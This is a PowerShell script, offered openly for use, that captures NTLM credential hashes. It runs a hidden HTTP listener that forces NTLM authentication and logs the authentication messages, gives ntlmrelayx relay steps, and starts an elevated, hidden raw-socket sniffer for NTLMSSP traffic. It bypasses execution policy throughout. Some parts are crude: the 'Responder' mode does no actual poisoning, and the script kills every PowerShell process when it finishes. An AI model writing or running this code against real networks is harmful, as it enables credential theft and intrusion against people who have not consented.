# Real-Time NTLM Hash Capture Script
# Save as: Capture-NTLM-Hashes.ps1

param(
    [string]$Mode = "Responder",
    [int]$Duration = 300,
    [string]$Interface = "eth0",
    [string]$OutputFile = "captured_hashes.txt"
)

Write-Host "=== NTLM Hash Capture Script ===" -ForegroundColor Cyan
Write-Host "Mode: $Mode" -ForegroundColor Yellow
Write-Host "Duration: $Duration seconds" -ForegroundColor Yellow

# Check for required tools
function Check-Tools {
    $tools = @("Responder", "Inveigh")
    $missing = @()
    
    foreach ($tool in $tools) {
        if (-not (Get-Command $tool -ErrorAction SilentlyContinue)) {
            $missing += $tool
        }
    }
    
    if ($missing.Count -gt 0) {
        Write-Host "[!] Missing tools: $($missing -join ', ')" -ForegroundColor Red
        return $false
    }
    return $true
}

# Method 1: Using built-in Responder-like functionality
function Start-ResponderCapture {
    param($Duration, $Interface, $OutputFile)
    
    Write-Host "`n[*] Starting NTLM capture via LLMNR/NBT-NS poisoning..." -ForegroundColor Green
    
    # This is a simplified version. In reality, you should use:
    # 1. Actual Responder tool (Python)
    # 2. Inveigh PowerShell module
    
    # Create a simple HTTP listener that captures NTLM
    $listenerScript = @'
$listener = New-Object System.Net.HttpListener
$listener.Prefixes.Add("http://+:8080/")
$listener.Start()
Write-Host "[+] HTTP listener started on port 8080"

while ($true) {
    $context = $listener.GetContext()
    $request = $context.Request
    $response = $context.Response
    
    # Check for NTLM auth
    $authHeader = $request.Headers["Authorization"]
    if ($authHeader -and $authHeader.StartsWith("NTLM")) {
        Write-Host "[+] NTLM Authentication captured!" -ForegroundColor Green
        
        # Parse NTLM message
        $ntlmData = $authHeader.Substring(5)  # Remove "NTLM "
        $bytes = [Convert]::FromBase64String($ntlmData)
        
        if ($bytes[8] -eq 3) {  # Type 3 message (Authentication)
            # Extract NetNTLMv2 hash components
            $hashString = [BitConverter]::ToString($bytes) -replace '-',''
            Add-Content -Path $OutputFile -Value "$(Get-Date) - NTLMv2 Hash captured"
            Add-Content -Path $OutputFile -Value "Full NTLM Data: $hashString"
            Add-Content -Path $OutputFile -Value ""
        }
    }
    
    # Require NTLM authentication
    $response.Headers.Add("WWW-Authenticate", "NTLM")
    $response.StatusCode = 401
    $response.Close()
}
'@
    
    # Save and execute listener
    $listenerPath = "$env:TEMP\ntlm_listener.ps1"
    $listenerScript.Replace('$OutputFile', "`"$OutputFile`"") | Out-File $listenerPath
    
    Start-Process powershell -ArgumentList "-NoProfile -ExecutionPolicy Bypass -File `"$listenerPath`"" -WindowStyle Hidden
    
    Write-Host "[+] Listener started. Trigger authentication attempts to capture hashes." -ForegroundColor Green
    Write-Host "[!] Methods to trigger:" -ForegroundColor Yellow
    Write-Host "    1. Access: \\$env:COMPUTERNAME\FAKE_SHARE" -ForegroundColor White
    Write-Host "    2. Visit: http://$env:COMPUTERNAME:8080/" -ForegroundColor White
    Write-Host "    3. Run: net use \\$env:COMPUTERNAME\IPC$" -ForegroundColor White
    
    Start-Sleep -Seconds $Duration
    Stop-Process -Name powershell -Force -ErrorAction SilentlyContinue
}

# Method 2: SMB Relay Capture
function Start-SMBRelay {
    param($Duration, $OutputFile)
    
    Write-Host "`n[*] Attempting SMB relay hash capture..." -ForegroundColor Green
    Write-Host "[!] This requires Impacket's ntlmrelayx.py" -ForegroundColor Yellow
    
    $relayScript = @'
# This is a placeholder for SMB relay setup
# Actual implementation requires Python and Impacket
Write-Host "[*] To capture hashes via SMB relay:"
Write-Host "    1. Install Python and Impacket"
Write-Host "    2. Run: python ntlmrelayx.py -tf targets.txt -smb2support"
Write-Host "    3. Force authentication to your relay server"
'@
    
    Write-Host $relayScript -ForegroundColor Gray
    Add-Content -Path $OutputFile -Value "SMB Relay setup instructions provided"
}

# Method 3: Network Sniffing for NTLM
function Start-NetworkSniffing {
    param($Duration, $OutputFile)
    
    Write-Host "`n[*] Starting network sniffing for NTLM traffic..." -ForegroundColor Green
    
    # Using PowerShell to sniff for NTLM on port 445
    $sniffScript = @'
# Requires admin privileges for raw socket access
try {
    $socket = New-Object System.Net.Sockets.Socket(
        [System.Net.Sockets.AddressFamily]::InterNetwork,
        [System.Net.Sockets.SocketType]::Raw,
        [System.Net.Sockets.ProtocolType]::IP
    )
    
    $socket.Bind((New-Object System.Net.IPEndPoint([System.Net.IPAddress]::Any, 0)))
    $socket.IOControl([System.Net.Sockets.IOControlCode]::ReceiveAll, [BitConverter]::GetBytes(1), $null)
    
    $buffer = New-Object byte[] 4096
    $endTime = (Get-Date).AddSeconds($Duration)
    
    while ((Get-Date) -lt $endTime) {
        $bytesRead = $socket.Receive($buffer)
        if ($bytesRead -gt 0) {
            $data = [System.Text.Encoding]::ASCII.GetString($buffer, 0, $bytesRead)
            if ($data.Contains("NTLMSSP")) {
                Write-Host "[+] NTLM traffic detected!" -ForegroundColor Green
                # Extract and parse NTLM message
                $ntlmIndex = $data.IndexOf("NTLMSSP")
                if ($ntlmIndex -ne -1) {
                    $ntlmData = $data.Substring($ntlmIndex)
                    Add-Content -Path $OutputFile -Value "NTLM Capture: $(Get-Date)"
                    Add-Content -Path $OutputFile -Value "Data: $([Convert]::ToBase64String([Text.Encoding]::ASCII.GetBytes($ntlmData)))"
                }
            }
        }
    }
} catch {
    Write-Host "[!] Sniffing failed (requires admin): $_" -ForegroundColor Red
}
'@
    
    $sniffPath = "$env:TEMP\ntlm_sniffer.ps1"
    $sniffScript.Replace('$Duration', $Duration).Replace('$OutputFile', "`"$OutputFile`"") | Out-File $sniffPath
    
    # Try to run with elevated privileges if needed
    try {
        Start-Process powershell -ArgumentList "-NoProfile -ExecutionPolicy Bypass -File `"$sniffPath`"" -Verb RunAs -WindowStyle Hidden
        Write-Host "[+] Sniffer started (requires admin)" -ForegroundColor Green
    } catch {
        Write-Host "[!] Could not start sniffer (admin required)" -ForegroundColor Red
    }
    
    Start-Sleep -Seconds $Duration
}

# Main execution
switch ($Mode) {
    "Responder" {
        Start-ResponderCapture -Duration $Duration -Interface $Interface -OutputFile $OutputFile
    }
    "SMBRelay" {
        Start-SMBRelay -Duration $Duration -OutputFile $OutputFile
    }
    "Sniffing" {
        Start-NetworkSniffing -Duration $Duration -OutputFile $OutputFile
    }
    default {
        Write-Host "[!] Invalid mode. Use: Responder, SMBRelay, or Sniffing" -ForegroundColor Red
    }
}

Write-Host "`n=== Capture Complete ===" -ForegroundColor Cyan
Write-Host "[+] Results saved to: $OutputFile" -ForegroundColor Green

# Display captured hashes if any
if (Test-Path $OutputFile) {
    Write-Host "`n=== Captured Data ===" -ForegroundColor Yellow
    Get-Content $OutputFile
}